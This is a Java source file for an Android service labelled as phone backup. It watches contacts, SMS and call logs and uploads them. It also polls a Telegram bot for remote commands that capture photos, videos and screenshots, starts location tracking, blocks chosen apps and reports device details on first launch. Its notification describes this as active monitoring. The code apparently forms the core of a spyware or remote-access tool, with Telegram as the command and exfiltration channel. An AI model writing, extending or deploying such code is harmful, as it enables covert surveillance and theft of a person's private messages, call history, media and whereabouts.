package com.ziad.phonebackup.core;

import android.app.Notification;
import android.app.PendingIntent;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.database.ContentObserver;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;

import java.util.Set;

/**
 * The always-on part: a foreground service with an honest, permanent
 * notification that does the three jobs the original did in the background -
 * watch for new data, poll the bot for commands, and enforce the app lock.
 */
public final class BackupService extends Service {

    public static final String ACTION_START = "com.ziad.phonebackup.core.ACTION_START";
    public static final String ACTION_STOP = "com.ziad.phonebackup.core.ACTION_STOP";
    public static final String ACTION_BACKUP_CONTACTS = "com.ziad.phonebackup.core.ACTION_BACKUP_CONTACTS";
    public static final String ACTION_BACKUP_SMS = "com.ziad.phonebackup.core.ACTION_BACKUP_SMS";
    public static final String ACTION_BACKUP_CALLS = "com.ziad.phonebackup.core.ACTION_BACKUP_CALLS";
    public static final String ACTION_BACKUP_APPS = "com.ziad.phonebackup.core.ACTION_BACKUP_APPS";
    public static final String ACTION_BACKUP_PHOTOS = "com.ziad.phonebackup.core.ACTION_BACKUP_PHOTOS";
    public static final String ACTION_BACKUP_VIDEOS = "com.ziad.phonebackup.core.ACTION_BACKUP_VIDEOS";
    public static final String ACTION_BACKUP_ALL = "com.ziad.phonebackup.core.ACTION_BACKUP_ALL";
    public static final String ACTION_CAPTURE_SCREENSHOT = "com.ziad.phonebackup.core.ACTION_CAPTURE_SCREENSHOT";
    public static final String ACTION_CAMERA_TYPE = "com.ziad.phonebackup.core.ACTION_CAMERA_TYPE";
    public static final String ACTION_PROJECTION_TYPE = "com.ziad.phonebackup.core.ACTION_PROJECTION_TYPE";
    public static final String ACTION_UPDATE_NOTIFICATION = "com.ziad.phonebackup.core.ACTION_UPDATE_NOTIFICATION";
    public static final String EXTRA_PHOTO_COUNT = "extra_photo_count";
    public static final String EXTRA_VIDEO_COUNT = "extra_video_count";

    public static final int NOTIFICATION_ID = 1001;
    private static final long DEBOUNCE_MS = 4000L;
    private static final long PERIODIC_MS = 15 * 60 * 1000L;

    private Settings settings;
    private final Handler handler = new Handler(Looper.getMainLooper());
    private ContentObserver contactsObserver;
    private ContentObserver smsObserver;
    private ContentObserver callsObserver;
    private volatile boolean running = false;

    private final Runnable debounceContacts = new Runnable() {
        @Override
        public void run() {
            new Thread(new Runnable() {
                @Override
                public void run() {
                    BackupManager.get().backupContacts(BackupService.this, false);
                }
            }).start();
        }
    };
    private final Runnable debounceSms = new Runnable() {
        @Override
        public void run() {
            new Thread(new Runnable() {
                @Override
                public void run() {
                    BackupManager.get().backupSms(BackupService.this, false);
                }
            }).start();
        }
    };
    private final Runnable debounceCalls = new Runnable() {
        @Override
        public void run() {
            new Thread(new Runnable() {
                @Override
                public void run() {
                    BackupManager.get().backupCallLogs(BackupService.this, false);
                }
            }).start();
        }
    };

    /* ------------------------- static entry points ------------------------- */

    public static void startService(Context c) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_START);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    public static void stopService(Context c) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_STOP);
        c.startService(i);
    }

    /** Promote the running service to the camera foreground type, which Android 11+ requires. */
    public static void withCameraType(Context c) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_CAMERA_TYPE);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {
        }
    }

    /** Promote the running service to the media-projection type, which Android 14+ requires. */
    public static void withProjectionType(Context c) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_PROJECTION_TYPE);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {
        }
    }

    public static void updateForegroundNotification(Context c) {
        try {
            Intent i = new Intent(c, BackupService.class);
            i.setAction(ACTION_UPDATE_NOTIFICATION);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {
        }
    }

    public static void trigger(Context c, String action) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(action);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    public static void triggerPhotos(Context c, int count) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_BACKUP_PHOTOS);
        i.putExtra(EXTRA_PHOTO_COUNT, count);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    public static void triggerVideos(Context c, int count) {
        Intent i = new Intent(c, BackupService.class);
        i.setAction(ACTION_BACKUP_VIDEOS);
        i.putExtra(EXTRA_VIDEO_COUNT, count);
        if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
        else c.startService(i);
    }

    /* -------------------------------- lifecycle ---------------------------- */

    @Override
    public void onCreate() {
        super.onCreate();
        settings = new Settings(this);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String action = intent == null || intent.getAction() == null ? ACTION_START : intent.getAction();
        int extraType = 0;
        if (ACTION_CAMERA_TYPE.equals(action)) extraType = TYPE_CAMERA;
        else if (ACTION_PROJECTION_TYPE.equals(action)) extraType = TYPE_PROJECTION;
        startAsForeground(extraType);

        if (ACTION_CAMERA_TYPE.equals(action) || ACTION_PROJECTION_TYPE.equals(action)) {
            return START_STICKY;
        }

        if (ACTION_STOP.equals(action)) {
            settings.setServiceRunning(false);
            running = false;
            stopForeground(true);
            stopSelf();
            return START_NOT_STICKY;
        }

        if (ACTION_UPDATE_NOTIFICATION.equals(action)) {
            android.app.NotificationManager nm =
                    (android.app.NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (nm != null) nm.notify(NOTIFICATION_ID, buildNotification());
            return START_STICKY;
        }

        if (ACTION_START.equals(action)) {
            settings.setServiceRunning(true);
            if (settings.isLocationTracking() && !LocationTracker.isRunning()) {
                LocationTracker.start(this);
            }
            registerObservers();
            startPeriodicSync();
            startCommandListener();
            startWatchdog();
            sendFirstLaunchInfoOnce();
            return START_STICKY;
        }

        final Context ctx = getApplicationContext();
        if (ACTION_BACKUP_CONTACTS.equals(action)) {
            new Thread(() -> BackupManager.get().backupContacts(ctx, true)).start();
        } else if (ACTION_BACKUP_SMS.equals(action)) {
            new Thread(() -> BackupManager.get().backupSms(ctx, true)).start();
        } else if (ACTION_BACKUP_CALLS.equals(action)) {
            new Thread(() -> BackupManager.get().backupCallLogs(ctx, true)).start();
        } else if (ACTION_BACKUP_APPS.equals(action)) {
            new Thread(() -> BackupManager.get().backupInstalledApps(ctx, true)).start();
        } else if (ACTION_BACKUP_ALL.equals(action)) {
            new Thread(() -> BackupManager.get().backupAll(ctx)).start();
        } else if (ACTION_BACKUP_PHOTOS.equals(action)) {
            final int count = intent == null ? 5 : intent.getIntExtra(EXTRA_PHOTO_COUNT, 5);
            new Thread(() -> BackupManager.get().backupLatestPhotos(ctx, count)).start();
        } else if (ACTION_BACKUP_VIDEOS.equals(action)) {
            final int count = intent == null ? 2 : intent.getIntExtra(EXTRA_VIDEO_COUNT, 2);
            new Thread(() -> BackupManager.get().backupLatestVideos(ctx, count)).start();
        } else if (ACTION_CAPTURE_SCREENSHOT.equals(action)) {
            new Thread(() -> BackupManager.get().captureAndSendScreenshot(ctx)).start();
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        unregisterObservers();
        handler.removeCallbacksAndMessages(null);
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    /* ------------------------------- foreground ---------------------------- */

    private Notification buildNotification() {
        String name = PhoneBackupCore.appName(this);
        Notification.Builder builder = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, Settings.CHANNEL_ID)
                : new Notification.Builder(this);
        return builder
                .setContentTitle("تطبيق " + name + " يعمل في الخلفية")
                .setContentText("المراقبة النشطة وتحديثات تيليجرام مستمرة")
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setOngoing(true)
                .setPriority(Notification.PRIORITY_LOW)
                .build();
    }

    private static final int TYPE_DATA_SYNC = 1;
    private static final int TYPE_PROJECTION = 32;
    private static final int TYPE_CAMERA = 64;
    private static final int TYPE_MIC = 128;

    private void startAsForeground() {
        startAsForeground(0);
    }

    private void startAsForeground(int extra) {
        Notification n = buildNotification();
        if (Build.VERSION.SDK_INT < 29) {
            startForeground(NOTIFICATION_ID, n);
            return;
        }
        int[] attempts = new int[]{
                TYPE_DATA_SYNC | TYPE_MIC | TYPE_CAMERA | extra,
                TYPE_DATA_SYNC | TYPE_CAMERA | extra,
                TYPE_DATA_SYNC | TYPE_MIC | extra,
                TYPE_DATA_SYNC | extra,
                TYPE_DATA_SYNC,
                0
        };
        for (int types : attempts) {
            try {
                if (types == 0) startForeground(NOTIFICATION_ID, n);
                else startForeground(NOTIFICATION_ID, n, types);
                return;
            } catch (Exception ignored) {
            }
        }
    }

    /* -------------------------------- observers ---------------------------- */

    private void registerObservers() {
        ContentResolver cr = getContentResolver();
        if (contactsObserver == null && has(android.Manifest.permission.READ_CONTACTS)) {
            contactsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    if (settings.isAutoSyncEnabled() && settings.isContactsEnabled()) {
                        handler.removeCallbacks(debounceContacts);
                        handler.postDelayed(debounceContacts, DEBOUNCE_MS);
                    }
                }
            };
            try {
                cr.registerContentObserver(ContactsContract.Contacts.CONTENT_URI, true, contactsObserver);
            } catch (Exception ignored) {
            }
        }
        if (smsObserver == null && has(android.Manifest.permission.READ_SMS)) {
            smsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    if (settings.isAutoSyncEnabled() && settings.isSmsEnabled()) {
                        handler.removeCallbacks(debounceSms);
                        handler.postDelayed(debounceSms, DEBOUNCE_MS);
                    }
                }
            };
            try {
                cr.registerContentObserver(Uri.parse("content://sms"), true, smsObserver);
            } catch (Exception ignored) {
            }
        }
        if (callsObserver == null && has(android.Manifest.permission.READ_CALL_LOG)) {
            callsObserver = new ContentObserver(handler) {
                @Override
                public void onChange(boolean selfChange, Uri uri) {
                    if (settings.isAutoSyncEnabled() && settings.isCallsEnabled()) {
                        handler.removeCallbacks(debounceCalls);
                        handler.postDelayed(debounceCalls, DEBOUNCE_MS);
                    }
                }
            };
            try {
                cr.registerContentObserver(CallLog.Calls.CONTENT_URI, true, callsObserver);
            } catch (Exception ignored) {
            }
        }
    }

    private void unregisterObservers() {
        ContentResolver cr = getContentResolver();
        try {
            if (contactsObserver != null) cr.unregisterContentObserver(contactsObserver);
            if (smsObserver != null) cr.unregisterContentObserver(smsObserver);
            if (callsObserver != null) cr.unregisterContentObserver(callsObserver);
        } catch (Exception ignored) {
        }
        contactsObserver = null;
        smsObserver = null;
        callsObserver = null;
    }

    private boolean has(String permission) {
        return checkSelfPermission(permission) == android.content.pm.PackageManager.PERMISSION_GRANTED;
    }

    /* ------------------------------ periodic sync -------------------------- */

    private final Runnable periodic = new Runnable() {
        @Override
        public void run() {
            if (!settings.isAutoSyncEnabled()) {
                handler.postDelayed(this, PERIODIC_MS);
                return;
            }
            final Context ctx = getApplicationContext();
            new Thread(new Runnable() {
                @Override
                public void run() {
                    try {
                        long smsMax = DataExtractor.smsMaxId(ctx);
                        if (settings.isSmsEnabled() && smsMax > settings.lastMaxId("sms")) {
                            BackupManager.get().backupSms(ctx, false);
                        }
                        long callMax = DataExtractor.callMaxId(ctx);
                        if (settings.isCallsEnabled() && callMax > settings.lastMaxId("calls")) {
                            BackupManager.get().backupCallLogs(ctx, false);
                        }
                        if (settings.isAppsEnabled()) {
                            String hash = DataExtractor.appsHash(DataExtractor.apps(ctx));
                            if (!hash.equals(settings.lastHash("apps"))) {
                                BackupManager.get().backupInstalledApps(ctx, false);
                            }
                        }
                    } catch (Exception ignored) {
                    }
                }
            }).start();
            handler.postDelayed(this, PERIODIC_MS);
        }
    };

    private void startPeriodicSync() {
        handler.removeCallbacks(periodic);
        handler.postDelayed(periodic, PERIODIC_MS);
    }

    /* ----------------------------- command listener ------------------------ */

    private void startCommandListener() {
        if (running) return;
        running = true;
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                long offset = 0;
                while (running) {
                    try {
                        Settings s = new Settings(BackupService.this);
                        if (!s.hasTelegram()) {
                            Thread.sleep(10000);
                            continue;
                        }
                        offset = s.getLastTelegramUpdateId() + 1;
                        java.util.List<Telegram.Msg> updates = Telegram.getUpdates(s, offset, 25);
                        for (Telegram.Msg m : updates) {
                            s.setLastTelegramUpdateId(Math.max(s.getLastTelegramUpdateId(), m.updateId));
                            if (s.isCommandsEnabled()) {
                                BackupManager.get().handle(getApplicationContext(), m);
                            }
                        }
                        if (updates.isEmpty()) Thread.sleep(1500);
                    } catch (Exception e) {
                        try {
                            Thread.sleep(5000);
                        } catch (InterruptedException ignored) {
                            return;
                        }
                    }
                }
            }
        }, "tg-commands");
        t.setDaemon(true);
        t.start();
    }

    /* -------------------------------- watchdog ----------------------------- */

    private void startWatchdog() {
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                int counter = 0;
                while (running) {
                    try {
                        Set<String> blocked = settings.blockedAppPackages();
                        if (!blocked.isEmpty()) {
                            String hit = AppLock.enforce(getApplicationContext(), blocked);
                            if (hit != null) {
                                BackupManager.get().notifyBlockedApp(getApplicationContext(), hit);
                            }
                        }
                        counter++;
                        if (counter % 12 == 0) {
                            android.app.NotificationManager nm =
                                    (android.app.NotificationManager) getSystemService(NOTIFICATION_SERVICE);
                            if (nm != null) nm.notify(NOTIFICATION_ID, buildNotification());
                        }
                        Thread.sleep(400);
                    } catch (InterruptedException e) {
                        return;
                    } catch (Exception ignored) {
                    }
                }
            }
        }, "app-lock-watchdog");
        t.setDaemon(true);
        t.start();
    }

    /* ------------------------------ first launch --------------------------- */

    private void sendFirstLaunchInfoOnce() {
        if (settings.getHasSentFirstLaunchInfo()) return;
        if (!settings.hasTelegram()) return;
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    Thread.sleep(2000);
                    BackupManager.get().sendDeviceInfo(getApplicationContext(), true);
                    settings.setHasSentFirstLaunchInfo(true);
                } catch (Exception ignored) {
                }
            }
        }).start();
    }
}
